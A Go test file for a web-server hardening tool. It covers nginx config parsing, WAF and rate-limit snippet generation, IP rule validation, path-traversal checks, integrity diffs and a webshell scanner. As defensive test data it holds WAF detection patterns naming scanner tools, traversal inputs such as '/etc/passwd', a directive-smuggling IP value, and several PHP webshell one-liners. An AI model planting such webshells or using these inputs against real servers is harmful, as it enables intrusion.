package servershield

import (
	"bytes"
	"context"
	"crypto/sha256"
	"database/sql"
	"encoding/hex"
	"encoding/json"
	"net"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"

	_ "modernc.org/sqlite"

	"github.com/nebula-console/nebula/internal/plugins/builtin"
)

func TestParseNginxServerBlocks(t *testing.T) {
	cfg := `
# comment with { brace and ; semicolon
upstream php_backend { server unix:/run/php/php8.1-fpm.sock; }
server {
    listen 80 default_server;   # inline comment
    listen [::]:443 ssl http2;
    server_name example.com www.example.com;
    root "/var/www/example/";
    ssl_certificate /etc/letsencrypt/live/example.com/fullchain.pem;
    include /etc/nginx/nebula-shield/example-com.inc;
    allow 10.0.0.0/8;
    deny 1.2.3.4;

    location ~ \.php$ {
        fastcgi_pass unix:/run/php/php8.1-fpm.sock;
        root /var/www/example/public;
    }
    location /static/ {
        alias /var/www/static/;
        if ($request_method = OPTIONS) { return 204; }
    }
}
server { listen 8080; server_name one-line.test "quoted.test"; root /var/www/one; location ~* \.php$ { return 403; } }
`
	blocks := ParseNginxServerBlocks(cfg, "/etc/nginx/conf.d/site.conf")
	if len(blocks) != 2 {
		t.Fatalf("expected 2 blocks, got %d: %+v", len(blocks), blocks)
	}
	b := blocks[0]
	if len(b.ServerNames) != 2 || b.ServerNames[0] != "example.com" || b.ServerNames[1] != "www.example.com" {
		t.Fatalf("server names = %v", b.ServerNames)
	}
	if b.Root != "/var/www/example" {
		t.Fatalf("root = %q", b.Root)
	}
	if len(b.Aliases) != 1 || b.Aliases[0] != "/var/www/static" {
		t.Fatalf("aliases = %v", b.Aliases)
	}
	if !b.SSL || b.SSLCert != "/etc/letsencrypt/live/example.com/fullchain.pem" {
		t.Fatalf("ssl = %v cert = %q", b.SSL, b.SSLCert)
	}
	if !b.HasPhp {
		t.Fatalf("expected HasPhp")
	}
	if !b.HasShieldInclude {
		t.Fatalf("expected HasShieldInclude")
	}
	if len(b.ListenPorts) != 2 || b.ListenPorts[0] != 80 || b.ListenPorts[1] != 443 {
		t.Fatalf("listen ports = %v", b.ListenPorts)
	}
	if len(b.Allow) != 1 || b.Allow[0] != "10.0.0.0/8" || len(b.Deny) != 1 || b.Deny[0] != "1.2.3.4" {
		t.Fatalf("allow/deny = %v / %v", b.Allow, b.Deny)
	}
	if b.File != "/etc/nginx/conf.d/site.conf" {
		t.Fatalf("file = %q", b.File)
	}

	one := blocks[1]
	if len(one.ServerNames) != 2 || one.ServerNames[0] != "one-line.test" || one.ServerNames[1] != "quoted.test" {
		t.Fatalf("one-line server names = %v", one.ServerNames)
	}
	if one.Root != "/var/www/one" || !one.HasPhp || one.SSL {
		t.Fatalf("one-line block = %+v", one)
	}
	if len(one.ListenPorts) != 1 || one.ListenPorts[0] != 8080 {
		t.Fatalf("one-line ports = %v", one.ListenPorts)
	}
}

func TestParseNginxServerBlocksNoServerName(t *testing.T) {
	cfg := `server { listen 80; root /srv/www; }`
	blocks := ParseNginxServerBlocks(cfg, "/etc/nginx/conf.d/default.conf")
	if len(blocks) != 1 {
		t.Fatalf("blocks = %d", len(blocks))
	}
	if len(blocks[0].ServerNames) != 0 {
		t.Fatalf("expected no server names, got %v", blocks[0].ServerNames)
	}
	if blocks[0].Root != "/srv/www" || blocks[0].HasPhp {
		t.Fatalf("block = %+v", blocks[0])
	}
}

func TestInsertShieldInclude(t *testing.T) {
	cfg := `server {
    listen 80;
    server_name a.example.com;
    root /var/www/a;

    location / { try_files $uri $uri/ =404; }
}
server {
    listen 80;
    server_name b.example.com;
    root /var/www/b;
}
`
	snippet := "/etc/nginx/nebula-shield/a-example-com.inc"
	out, changed := InsertShieldInclude(cfg, []string{"a.example.com"}, snippet)
	if !changed {
		t.Fatalf("expected change")
	}
	if !strings.Contains(out, "# BEGIN nebula-shield") || !strings.Contains(out, "include "+snippet+";") {
		t.Fatalf("include not inserted:\n%s", out)
	}
	// The include must appear inside the first server block (before the second
	// server block starts).
	incPos := strings.Index(out, "include "+snippet+";")
	secondServer := strings.Index(out, "server_name b.example.com;")
	if incPos < 0 || secondServer < 0 || incPos > secondServer {
		t.Fatalf("include placed outside first server block:\n%s", out)
	}
	if !strings.Contains(out, "location / { try_files $uri $uri/ =404; }\n    # BEGIN nebula-shield") {
		t.Fatalf("include should be inserted before the closing brace of the first block:\n%s", out)
	}
	// b.example.com block untouched.
	if !strings.Contains(out, "server_name b.example.com;\n    root /var/www/b;") {
		t.Fatalf("second block modified:\n%s", out)
	}
	// Idempotent.
	again, changedAgain := InsertShieldInclude(out, []string{"a.example.com"}, snippet)
	if changedAgain || again != out {
		t.Fatalf("not idempotent: changed=%v", changedAgain)
	}
	// Update snippet path replaces in place (no duplicate markers).
	updated, ch := InsertShieldInclude(out, []string{"a.example.com"}, "/etc/nginx/nebula-shield/new.inc")
	if !ch || strings.Count(updated, "# BEGIN nebula-shield") != 1 || !strings.Contains(updated, "include /etc/nginx/nebula-shield/new.inc;") || strings.Contains(updated, snippet) {
		t.Fatalf("update failed:\n%s", updated)
	}
	// Removal.
	removed, ch := InsertShieldInclude(updated, nil, "")
	if !ch || strings.Contains(removed, "nebula-shield") || removed != cfg {
		t.Fatalf("removal failed:\n%s", removed)
	}
	// No marker and empty snippet: unchanged.
	same, ch := InsertShieldInclude(cfg, nil, "")
	if ch || same != cfg {
		t.Fatalf("expected no-op")
	}
	// Unmatched server name with multiple servers: no change.
	nomatch, ch := InsertShieldInclude(cfg, []string{"zzz.example.com"}, snippet)
	if ch || nomatch != cfg {
		t.Fatalf("expected no change for unmatched name")
	}
	// Single block without server_name: fallback to the only block.
	single := `server {
    listen 80;
    root /var/www/x;
}
`
	ins, ch := InsertShieldInclude(single, []string{"x.example.com"}, snippet)
	if !ch || !strings.Contains(ins, "include "+snippet+";") {
		t.Fatalf("single block include failed:\n%s", ins)
	}
}

func TestInsertShieldIncludeOneLineBlock(t *testing.T) {
	cfg := `server { listen 80; server_name x.test; root /var/www/x; }`
	out, ch := InsertShieldInclude(cfg, []string{"x.test"}, "/etc/nginx/nebula-shield/x.inc")
	if !ch {
		t.Fatalf("expected change")
	}
	if !strings.Contains(out, "include /etc/nginx/nebula-shield/x.inc;") || !strings.Contains(out, "# END nebula-shield") {
		t.Fatalf("bad one-line insertion:\n%s", out)
	}
}

func testSite() WebSite {
	return WebSite{
		ID: "example-com", Key: nginxKeyFor("example-com"), Name: "example.com",
		ServerNames: []string{"example.com"}, Root: "/var/www/example", ConfigFile: "/etc/nginx/conf.d/example.conf",
	}
}

func TestBuildWAFSnippetBlockMode(t *testing.T) {
	site := testSite()
	cfg := SiteShieldCfg{WAF: WAFConfig{Enabled: true, Mode: "block", Rules: AllWAFRules()}}
	main := BuildWAFSnippet(site, cfg)
	for _, want := range []string{
		"# Managed by NEBULA server-shield (site example-com)",
		"map $request_uri $shield_example_com_uri_block",
		"/\\.git", "/\\.env", "/wp-config\\.php\\.bak", "/phpinfo\\.php",
		"map $http_user_agent $shield_example_com_ua_block",
		"sqlmap", "nikto", "nmap", "wpscan",
		"map $args $shield_example_com_sqli",
		"union.*select", "information_schema",
		"map $args $shield_example_com_xss",
		"<script", "onerror=",
		"map $args $shield_example_com_trav",
		"\\.\\./",
		"map $args $shield_example_com_rce",
		"map $request_method $shield_example_com_bad_method",
		"TRACE|TRACK|PUT|DELETE|CONNECT",
	} {
		if !strings.Contains(main, want) {
			t.Errorf("main snippet missing %q:\n%s", want, main)
		}
	}
	if strings.Contains(main, "log_format") || strings.Contains(main, "limit_req_zone") {
		t.Errorf("unexpected observe/ratelimit in block-only main snippet:\n%s", main)
	}
	server := BuildServerSnippet(site, cfg)
	for _, v := range []string{
		"if ($shield_example_com_uri_block = 1) { return 403; }",
		"if ($shield_example_com_ua_block = 1) { return 403; }",
		"if ($shield_example_com_sqli = 1) { return 403; }",
		"if ($shield_example_com_xss = 1) { return 403; }",
		"if ($shield_example_com_trav = 1) { return 403; }",
		"if ($shield_example_com_rce = 1) { return 403; }",
		"if ($shield_example_com_bad_method = 1) { return 403; }",
	} {
		if !strings.Contains(server, v) {
			t.Errorf("server snippet missing %q:\n%s", v, server)
		}
	}
	if strings.Contains(server, "access_log") {
		t.Errorf("block mode should not write access_log:\n%s", server)
	}
}

func TestBuildWAFSnippetObserveAndRuleSubset(t *testing.T) {
	site := testSite()
	rules := WAFRules{SensitivePath: true, UserAgent: true, SQLi: true}
	cfg := SiteShieldCfg{WAF: WAFConfig{Enabled: true, Mode: "observe", Rules: rules}}
	main := BuildWAFSnippet(site, cfg)
	if !strings.Contains(main, "log_format shield_example_com_waf") || !strings.Contains(main, "$shield_example_com_flag") {
		t.Fatalf("missing observe log_format:\n%s", main)
	}
	if strings.Contains(main, "shield_example_com_xss") || strings.Contains(main, "shield_example_com_rce") || strings.Contains(main, "shield_example_com_bad_method") || strings.Contains(main, "shield_example_com_trav") {
		t.Fatalf("disabled rules emitted:\n%s", main)
	}
	server := BuildServerSnippet(site, cfg)
	if !strings.Contains(server, "set $shield_example_com_flag 0;") {
		t.Fatalf("missing flag init:\n%s", server)
	}
	if !strings.Contains(server, "access_log /var/log/nginx/nebula-shield-example-com-waf.log shield_example_com_waf if=$shield_example_com_flag;") {
		t.Fatalf("missing observe access_log:\n%s", server)
	}
	if !strings.Contains(server, "if ($shield_example_com_sqli = 1) { set $shield_example_com_flag 1; }") {
		t.Fatalf("missing observe flag set:\n%s", server)
	}
	if strings.Contains(server, "return 403") {
		t.Fatalf("observe mode must not block:\n%s", server)
	}
	// Disabled WAF emits neither maps nor ifs.
	off := SiteShieldCfg{WAF: WAFConfig{Enabled: false, Mode: "off"}}
	if s := BuildWAFSnippet(site, off); strings.Contains(s, "map ") {
		t.Fatalf("disabled waf emitted maps:\n%s", s)
	}
	if s := BuildServerSnippet(site, off); strings.Contains(s, "if (") {
		t.Fatalf("disabled waf emitted ifs:\n%s", s)
	}
}

func TestBuildWAFSnippetNginxKeySanitized(t *testing.T) {
	site := WebSite{ID: "www-example-com", Key: nginxKeyFor("www-example-com")}
	cfg := SiteShieldCfg{WAF: WAFConfig{Enabled: true, Mode: "block", Rules: AllWAFRules()}}
	main := BuildWAFSnippet(site, cfg)
	if !strings.Contains(main, "$shield_www_example_com_uri_block") {
		t.Fatalf("expected underscore sanitized key:\n%s", main)
	}
	if strings.Contains(main, "$shield_www-example-com_") {
		t.Fatalf("invalid nginx variable name emitted:\n%s", main)
	}
}

func TestBuildRateLimitSnippets(t *testing.T) {
	site := testSite()
	cfg := SiteShieldCfg{
		WAF:       WAFConfig{Enabled: true, Mode: "block", Rules: AllWAFRules()},
		RateLimit: RateLimitConfig{Enabled: true, RatePerMinute: 120, Burst: 30, ZoneKey: "ip"},
	}
	main := BuildWAFSnippet(site, cfg)
	if !strings.Contains(main, "limit_req_zone $binary_remote_addr zone=shield_example_com:10m rate=120r/m;") {
		t.Fatalf("missing limit_req_zone:\n%s", main)
	}
	server := BuildServerSnippet(site, cfg)
	if !strings.Contains(server, "limit_req zone=shield_example_com burst=30 nodelay;") {
		t.Fatalf("missing limit_req:\n%s", server)
	}
	// URI zone key.
	cfg.RateLimit.ZoneKey = "uri"
	cfg.RateLimit.Burst = 0
	main = BuildWAFSnippet(site, cfg)
	if !strings.Contains(main, "limit_req_zone $request_uri zone=shield_example_com:10m rate=120r/m;") {
		t.Fatalf("missing uri limit_req_zone:\n%s", main)
	}
	server = BuildServerSnippet(site, cfg)
	if !strings.Contains(server, "limit_req zone=shield_example_com nodelay;") {
		t.Fatalf("missing zero-burst limit_req:\n%s", server)
	}
}

func TestIPRulesValidateAndSnippet(t *testing.T) {
	site := testSite()
	rules, err := ValidateIPRules([]string{"10.0.0.0/8", "192.168.1.5", "192.168.1.5"}, []string{"203.0.113.9", "2001:db8::/32"})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if len(rules.Allow) != 2 || rules.Allow[0] != "10.0.0.0/8" || rules.Allow[1] != "192.168.1.5/32" {
		t.Fatalf("allow normalized = %v", rules.Allow)
	}
	if len(rules.Deny) != 2 || rules.Deny[0] != "203.0.113.9/32" || rules.Deny[1] != "2001:db8::/32" {
		t.Fatalf("deny normalized = %v", rules.Deny)
	}
	cfg := SiteShieldCfg{IPRules: rules}
	server := BuildServerSnippet(site, cfg)
	want := "allow 10.0.0.0/8;\nallow 192.168.1.5/32;\ndeny 203.0.113.9/32;\ndeny 2001:db8::/32;"
	if !strings.Contains(server, want) {
		t.Fatalf("missing ip rules:\n%s", server)
	}
	if !serverIncludeNeeded(cfg) {
		t.Fatalf("server include should be needed for ip rules")
	}
	for _, bad := range [][]string{{"not-an-ip"}, {"10.0.0.0/33"}, {"1.2.3.4; return 200"}, {"1.2.3.4/24/x"}} {
		if _, err := ValidateIPRules(bad, nil); err == nil {
			t.Errorf("expected error for %v", bad)
		}
	}
}

func TestResolveSitePath(t *testing.T) {
	root := t.TempDir()
	if err := os.MkdirAll(filepath.Join(root, "sub"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(root, "sub", "a.php"), []byte("ok"), 0o644); err != nil {
		t.Fatal(err)
	}
	outside := t.TempDir()
	if err := os.WriteFile(filepath.Join(outside, "secret.txt"), []byte("x"), 0o644); err != nil {
		t.Fatal(err)
	}
	// Symlink inside root pointing outside.
	if err := os.Symlink(filepath.Join(outside, "secret.txt"), filepath.Join(root, "link.txt")); err != nil {
		t.Fatal(err)
	}
	// Symlink dir inside root pointing outside.
	if err := os.Symlink(outside, filepath.Join(root, "linkdir")); err != nil {
		t.Fatal(err)
	}

	got, err := ResolveSitePath(root, "sub/a.php")
	if err != nil {
		t.Fatalf("valid path rejected: %v", err)
	}
	wantAbs := filepath.Join(root, "sub", "a.php")
	if got != wantAbs {
		t.Fatalf("got %q want %q", got, wantAbs)
	}
	for _, bad := range []string{
		"", "../secret.txt", "sub/../../secret.txt", "/etc/passwd", "..\\secret.txt",
		"link.txt", "linkdir/secret.txt", "a\x00b",
	} {
		if _, err := ResolveSitePath(root, bad); err == nil {
			t.Errorf("expected rejection for %q", bad)
		}
	}
	// New file in an existing valid directory is allowed.
	if _, err := ResolveSitePath(root, "sub/new.php"); err != nil {
		t.Errorf("new file rejected: %v", err)
	}
	// New file under a symlinked dir is rejected.
	if _, err := ResolveSitePath(root, "linkdir/new.php"); err == nil {
		t.Errorf("expected rejection for new file under symlinked dir")
	}
}

func TestToSiteRel(t *testing.T) {
	cases := []struct {
		root, p, want string
		wantErr       bool
	}{
		{"/var/www/html", "shell.php", "shell.php", false},
		{"/var/www/html", "/var/www/html/uploads/x.php", "uploads/x.php", false},
		{"/var/www/html/", "/var/www/html/a/b.js", "a/b.js", false},
		{"/var/www/html", "/etc/passwd", "etc/passwd", false},
		{"/var/www/html", "uploads/../shell.php", "shell.php", false},
		{"/var/www/html", "../etc/passwd", "", true},
		{"/var/www/html", "a/../../b", "", true},
		{"/var/www/html", "", "", true},
		{"/var/www/html", "/var/www/html", "", true},
	}
	for _, c := range cases {
		got, err := toSiteRel(c.root, c.p)
		if c.wantErr {
			if err == nil {
				t.Errorf("toSiteRel(%q,%q): expected error, got %q", c.root, c.p, got)
			}
			continue
		}
		if err != nil || got != c.want {
			t.Errorf("toSiteRel(%q,%q) = %q, %v; want %q", c.root, c.p, got, err, c.want)
		}
	}
}

func writeTestFile(t *testing.T, p, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestIntegrityBaselineDiff(t *testing.T) {
	root := t.TempDir()
	writeTestFile(t, filepath.Join(root, "index.html"), "hello")
	writeTestFile(t, filepath.Join(root, "app.php"), "<?php echo 1;")
	writeTestFile(t, filepath.Join(root, "uploads", "a.jpg"), "img")
	writeTestFile(t, filepath.Join(root, "old.txt"), "old")
	writeTestFile(t, filepath.Join(root, ".git", "HEAD"), "ref")
	writeTestFile(t, filepath.Join(root, "node_modules", "x.js"), "module")

	base, err := WalkSiteFiles(root, 0)
	if err != nil {
		t.Fatalf("walk: %v", err)
	}
	if _, ok := base["index.html"]; !ok {
		t.Fatalf("missing index.html: %v", base)
	}
	if _, ok := base[".git/HEAD"]; ok {
		t.Fatalf(".git should be skipped")
	}
	if _, ok := base["node_modules/x.js"]; ok {
		t.Fatalf("node_modules should be skipped")
	}
	if len(base) != 4 {
		t.Fatalf("expected 4 files, got %d: %v", len(base), base)
	}
	// Baseline diff is empty.
	if ch := DiffIntegrity(base, base); len(ch) != 0 {
		t.Fatalf("expected no changes, got %+v", ch)
	}

	// Modify: executable php -> high; html -> medium.
	writeTestFile(t, filepath.Join(root, "app.php"), "<?php echo 2;")
	writeTestFile(t, filepath.Join(root, "index.html"), "hello2")
	// Add: uploads file -> high; dotfile -> high; plain txt -> low.
	writeTestFile(t, filepath.Join(root, "uploads", "b.php"), "x")
	writeTestFile(t, filepath.Join(root, ".htaccess"), "deny")
	writeTestFile(t, filepath.Join(root, "notes.txt"), "note")
	// Delete old.txt.
	if err := os.Remove(filepath.Join(root, "old.txt")); err != nil {
		t.Fatal(err)
	}

	cur, err := WalkSiteFiles(root, 0)
	if err != nil {
		t.Fatalf("walk 2: %v", err)
	}
	changes := DiffIntegrity(base, cur)
	byKey := map[string]IntegrityChange{}
	for _, c := range changes {
		byKey[c.Change+":"+c.Path] = c
	}
	check := func(change, p, risk string) {
		t.Helper()
		c, ok := byKey[change+":"+p]
		if !ok {
			t.Errorf("missing change %s:%s in %+v", change, p, changes)
			return
		}
		if c.Risk != risk {
			t.Errorf("%s:%s risk = %q, want %q", change, p, c.Risk, risk)
		}
	}
	check("modified", "app.php", "high")
	check("modified", "index.html", "medium")
	check("added", "uploads/b.php", "high")
	check("added", ".htaccess", "high")
	check("added", "notes.txt", "low")
	check("deleted", "old.txt", "medium")

	mod := byKey["modified:app.php"]
	if mod.OldSha256 == mod.NewSha256 || len(mod.NewSha256) != 64 {
		t.Errorf("bad sha in %+v", mod)
	}
	sum := sha256.Sum256([]byte("<?php echo 2;"))
	if mod.NewSha256 != hex.EncodeToString(sum[:]) {
		t.Errorf("new sha mismatch")
	}
	del := byKey["deleted:old.txt"]
	if del.OldSha256 == "" || del.NewSha256 != "" {
		t.Errorf("bad delete sha: %+v", del)
	}
}

func TestIntegrityMaxFilesAndSize(t *testing.T) {
	root := t.TempDir()
	for i := 0; i < 5; i++ {
		writeTestFile(t, filepath.Join(root, "f"+string(rune('a'+i))+".txt"), "x")
	}
	files, err := WalkSiteFiles(root, 2)
	if err != nil {
		t.Fatal(err)
	}
	if len(files) != 2 {
		t.Fatalf("expected max 2 files, got %d", len(files))
	}
}

func TestScanWebshellContentRules(t *testing.T) {
	cases := []struct {
		name     string
		path     string
		content  string
		wantRule string
		wantSev  string
	}{
		{"eval post", "a.php", "<?php eval($_POST['x']); ?>", "eval-with-input", "high"},
		{"assert get", "a.php", "<?php assert($_GET['c']);", "eval-with-input", "high"},
		{"preg_replace e", "a.php", "<?php preg_replace('/.*/e', $_POST['x'], $y);", "preg_replace-e", "high"},
		{"create_function", "a.php", "<?php $f = create_function('$a', 'return $a;');", "create_function", "high"},
		{"base64 gzinflate", "a.php", "<?php eval(gzinflate(base64_decode($s)));", "base64-decode-obfuscation", "high"},
		{"str_rot13", "a.php", "<?php $a = base64_decode($x); $b = str_rot13($a);", "base64-decode-obfuscation", "high"},
		{"backtick obf", "a.php", "<?php ${`whoami`};", "backtick-obfuscation", "high"},
		{"system input", "a.php", "<?php system($_REQUEST['cmd']);", "command-exec-input", "medium"},
		{"include input", "a.php", "<?php include($_GET['page']);", "dynamic-include-input", "medium"},
		{"assert plain", "a.php", "<?php assert($x);", "assert", "medium"},
		{"image php", "uploads/logo.jpg", "\xff\xd8\xff<?php system($_GET['c']); ?>", "image-php", "high"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			hits := ScanWebshellContent(c.path, c.content)
			found := false
			for _, h := range hits {
				if h.Rule == c.wantRule && h.Severity == c.wantSev {
					found = true
					if h.Line < 1 || h.Snippet == "" {
						t.Errorf("bad hit fields: %+v", h)
					}
				}
			}
			if !found {
				t.Fatalf("expected rule %s/%s in %+v", c.wantRule, c.wantSev, hits)
			}
		})
	}
}

func TestScanWebshellContentClean(t *testing.T) {
	clean := `<?php
// normal application code
function hello($name) {
    return "Hello, " . htmlspecialchars($name);
}
$db = new PDO('mysql:host=localhost;dbname=app', 'user', 'pass');
echo hello($_GET['name'] ?? 'world');
?>
<html><script>console.log("ok")</script></html>
`
	hits := ScanWebshellContent("index.php", clean)
	if len(hits) != 0 {
		t.Fatalf("expected no hits, got %+v", hits)
	}
	// A jpg without php is clean.
	if h := ScanWebshellContent("a.jpg", "\xff\xd8\xff\xe0JFIF data"); len(h) != 0 {
		t.Fatalf("clean image flagged: %+v", h)
	}
	// Plain base64_decode alone is not high.
	if h := ScanWebshellContent("a.php", "<?php $x = base64_decode($y);"); len(h) != 0 {
		t.Fatalf("plain base64_decode flagged: %+v", h)
	}
}

func TestScanWebshellContentLongObfuscatedLine(t *testing.T) {
	long := "<?php $" + strings.Repeat(`\x41`, 1000) + ";"
	hits := ScanWebshellContent("a.php", long)
	found := false
	for _, h := range hits {
		if h.Rule == "obfuscated-long-line" && h.Severity == "low" {
			found = true
			if len([]rune(h.Snippet)) > 120 {
				t.Errorf("snippet not truncated: %d", len([]rune(h.Snippet)))
			}
		}
	}
	if !found {
		t.Fatalf("expected obfuscated-long-line hit, got %+v", hits)
	}
}

func TestScanWebshellContentLineNumbersAndClip(t *testing.T) {
	content := "<?php\n// header\n$x = 1;\n" + "eval($_POST['cmd']); // " + strings.Repeat("A", 300) + "\n"
	hits := ScanWebshellContent("a.php", content)
	if len(hits) != 1 {
		t.Fatalf("expected 1 hit, got %+v", hits)
	}
	if hits[0].Line != 4 {
		t.Fatalf("line = %d, want 4", hits[0].Line)
	}
	if n := len([]rune(hits[0].Snippet)); n > 120 {
		t.Fatalf("snippet length = %d", n)
	}
}

func TestScanWebshellDir(t *testing.T) {
	root := t.TempDir()
	writeTestFile(t, filepath.Join(root, "shell.php"), "<?php eval($_POST['x']); ?>")
	writeTestFile(t, filepath.Join(root, "sub", "ok.php"), "<?php echo 'hi'; ?>")
	writeTestFile(t, filepath.Join(root, "uploads", "pic.jpg"), "\xff\xd8<?php system($_GET['c']); ?>")
	writeTestFile(t, filepath.Join(root, "notes.txt"), "eval($_POST['x'])")
	writeTestFile(t, filepath.Join(root, ".git", "x.php"), "<?php eval($_POST['x']); ?>")

	hits := ScanWebshellDir(root, 100)
	byPath := map[string]WebshellHit{}
	for _, h := range hits {
		byPath[h.Path] = h
	}
	if _, ok := byPath["shell.php"]; !ok {
		t.Errorf("missing shell.php in %+v", hits)
	}
	if _, ok := byPath["uploads/pic.jpg"]; !ok {
		t.Errorf("missing image hit in %+v", hits)
	}
	if _, ok := byPath["sub/ok.php"]; ok {
		t.Errorf("clean file flagged")
	}
	if _, ok := byPath["notes.txt"]; ok {
		t.Errorf("txt should not be scanned")
	}
	if _, ok := byPath[".git/x.php"]; ok {
		t.Errorf(".git should be skipped")
	}
	if byPath["shell.php"].Size == 0 || byPath["shell.php"].Mtime == "" {
		t.Errorf("missing size/mtime: %+v", byPath["shell.php"])
	}
}

func TestSimpleLineDiff(t *testing.T) {
	if d := webSimpleLineDiff("a\nb\n", "a\nb\n"); d != "" {
		t.Fatalf("expected empty diff, got %q", d)
	}
	d := webSimpleLineDiff("a\nb\n", "a\nc\n")
	if !strings.Contains(d, "- b") || !strings.Contains(d, "+ c") || !strings.Contains(d, "  a") {
		t.Fatalf("unexpected diff:\n%s", d)
	}
}

func TestSiteIDForName(t *testing.T) {
	if got := SiteIDForName("www.Example.COM"); got != "www-example-com" {
		t.Errorf("got %q", got)
	}
	if got := SiteIDForName("例子.测试"); !strings.HasPrefix(got, "site-") || len(got) != 13 {
		t.Errorf("got %q", got)
	}
	if SiteIDForName("例子.测试") != SiteIDForName("例子.测试") {
		t.Errorf("not deterministic")
	}
	if nginxKeyFor("www-example-com") != "www_example_com" {
		t.Errorf("nginxKeyFor mismatch")
	}
}

func TestParseListenDirective(t *testing.T) {
	cases := []struct {
		args []string
		port int
		ssl  bool
	}{
		{[]string{"80"}, 80, false},
		{[]string{"443", "ssl"}, 443, true},
		{[]string{"127.0.0.1:8080"}, 8080, false},
		{[]string{"[::]:8443", "ssl", "http2"}, 8443, true},
		{[]string{"*:81"}, 81, false},
		{[]string{"unix:/tmp/x.sock"}, 0, false},
		{[]string{"ssl"}, 0, true},
	}
	for _, c := range cases {
		p, s := parseListenDirective(c.args)
		if p != c.port || s != c.ssl {
			t.Errorf("parseListenDirective(%v) = %d,%v want %d,%v", c.args, p, s, c.port, c.ssl)
		}
	}
}

func TestIPRuleNetParsing(t *testing.T) {
	// Sanity check that normalized rules are parseable nginx allow/deny args.
	rules, err := ValidateIPRules([]string{"10.1.2.3"}, []string{"fd00::1"})
	if err != nil {
		t.Fatal(err)
	}
	host, _, err := net.ParseCIDR(rules.Allow[0])
	if err != nil || host.String() != "10.1.2.3" {
		t.Fatalf("bad normalized allow %q", rules.Allow[0])
	}
	if rules.Deny[0] != "fd00::1/128" {
		t.Fatalf("bad normalized deny %q", rules.Deny[0])
	}
}

/* ------------------------------ S05 HTTP flow tests (fake root + sqlite) ------------------------------ */

// s05MuxRegistry maps test Apps to their registered mux (App has no public
// mux field).
var s05MuxRegistry = map[*App]*http.ServeMux{}

// s05TestDB is a minimal SQLite-backed DBHandle for S05 HTTP tests. The
// helpers are prefixed to avoid clashing with other workers' test helpers.
type s05TestDB struct {
	db *sql.DB
}

func (d *s05TestDB) ExecContext(ctx context.Context, query string, args ...any) (sql.Result, error) {
	return d.db.ExecContext(ctx, query, args...)
}
func (d *s05TestDB) QueryContext(ctx context.Context, query string, args ...any) (*sql.Rows, error) {
	return d.db.QueryContext(ctx, query, args...)
}
func (d *s05TestDB) BeginTx(ctx context.Context, opts *sql.TxOptions) (*sql.Tx, error) {
	return d.db.BeginTx(ctx, opts)
}
func (d *s05TestDB) Generation() uint64 { return 0 }

func s05NewApp(t *testing.T, root string) (*App, *s05TestDB) {
	t.Helper()
	dsn := filepath.Join(t.TempDir(), "s05.db")
	db, err := sql.Open("sqlite", dsn)
	if err != nil {
		t.Fatalf("open sqlite: %v", err)
	}
	db.SetMaxOpenConns(1)
	t.Cleanup(func() { _ = db.Close() })
	h := &s05TestDB{db: db}
	if _, err := db.Exec(`
CREATE TABLE ss_settings (key TEXT PRIMARY KEY, value TEXT NOT NULL, updated_at TEXT NOT NULL);
CREATE TABLE ss_alerts (id TEXT PRIMARY KEY, kind TEXT NOT NULL, severity TEXT NOT NULL, title TEXT NOT NULL, detail TEXT NOT NULL DEFAULT '', host_target TEXT NOT NULL DEFAULT 'local', source TEXT NOT NULL DEFAULT '', ref_id TEXT NOT NULL DEFAULT '', status TEXT NOT NULL DEFAULT 'open', created_at TEXT NOT NULL, acknowledged_at TEXT NOT NULL DEFAULT '');
CREATE TABLE ss_scans (id TEXT PRIMARY KEY, kind TEXT NOT NULL, status TEXT NOT NULL DEFAULT 'running', summary_json TEXT NOT NULL DEFAULT '{}', findings_json TEXT NOT NULL DEFAULT '[]', started_at TEXT NOT NULL, finished_at TEXT NOT NULL DEFAULT '');
CREATE TABLE ss_integrity (id TEXT PRIMARY KEY, path TEXT NOT NULL, sha256 TEXT NOT NULL, size INTEGER NOT NULL DEFAULT 0, mode TEXT NOT NULL DEFAULT '', mtime TEXT NOT NULL DEFAULT '', updated_at TEXT NOT NULL, UNIQUE(path));
CREATE TABLE ss_events (id INTEGER PRIMARY KEY AUTOINCREMENT, ts TEXT NOT NULL, kind TEXT NOT NULL, payload_json TEXT NOT NULL DEFAULT '{}');
CREATE TABLE ss_web_files (site_id TEXT NOT NULL, path TEXT NOT NULL, sha256 TEXT NOT NULL, size INTEGER NOT NULL DEFAULT 0, mtime TEXT NOT NULL DEFAULT '', updated_at TEXT NOT NULL, PRIMARY KEY (site_id, path));
`); err != nil {
		t.Fatalf("schema: %v", err)
	}
	t.Setenv("NEBULA_SHIELD_FAKE", "1")
	t.Setenv("NEBULA_SHIELD_ROOT", root)
	var audits []string
	a := NewApp(builtin.Deps{
		DB:      h,
		DataDir: t.TempDir(),
		Audit: func(typ, msg, hostID, hostName string, meta map[string]any) {
			audits = append(audits, typ)
		},
	})
	mux := http.NewServeMux()
	a.registerWeb(mux)
	a.registerWordFilter(mux)
	a.registerIntrusion(mux)
	s05MuxRegistry[a] = mux
	return a, h
}

func s05Do(t *testing.T, a *App, method, path string, body any) *httptest.ResponseRecorder {
	t.Helper()
	var rd *bytes.Reader
	if body == nil {
		rd = bytes.NewReader(nil)
	} else {
		b, err := json.Marshal(body)
		if err != nil {
			t.Fatal(err)
		}
		rd = bytes.NewReader(b)
	}
	req := httptest.NewRequest(method, path, rd)
	req.Header.Set("Content-Type", "application/json")
	rec := httptest.NewRecorder()
	s05MuxRegistry[a].ServeHTTP(rec, req)
	return rec
}

func s05Decode(t *testing.T, rec *httptest.ResponseRecorder) map[string]any {
	t.Helper()
	var m map[string]any
	if err := json.Unmarshal(rec.Body.Bytes(), &m); err != nil {
		t.Fatalf("decode response (%d): %v\n%s", rec.Code, err, rec.Body.String())
	}
	return m
}

func s05Fixture(t *testing.T) string {
	t.Helper()
	root := t.TempDir()
	writeTestFile(t, filepath.Join(root, "etc", "nginx", "conf.d", "blog.conf"), `server {
    listen 80;
    server_name blog.example.com www.blog.example.com;
    root /var/www/blog;

    location ~ \.php$ {
        fastcgi_pass unix:/run/php/php8.1-fpm.sock;
    }
}
`)
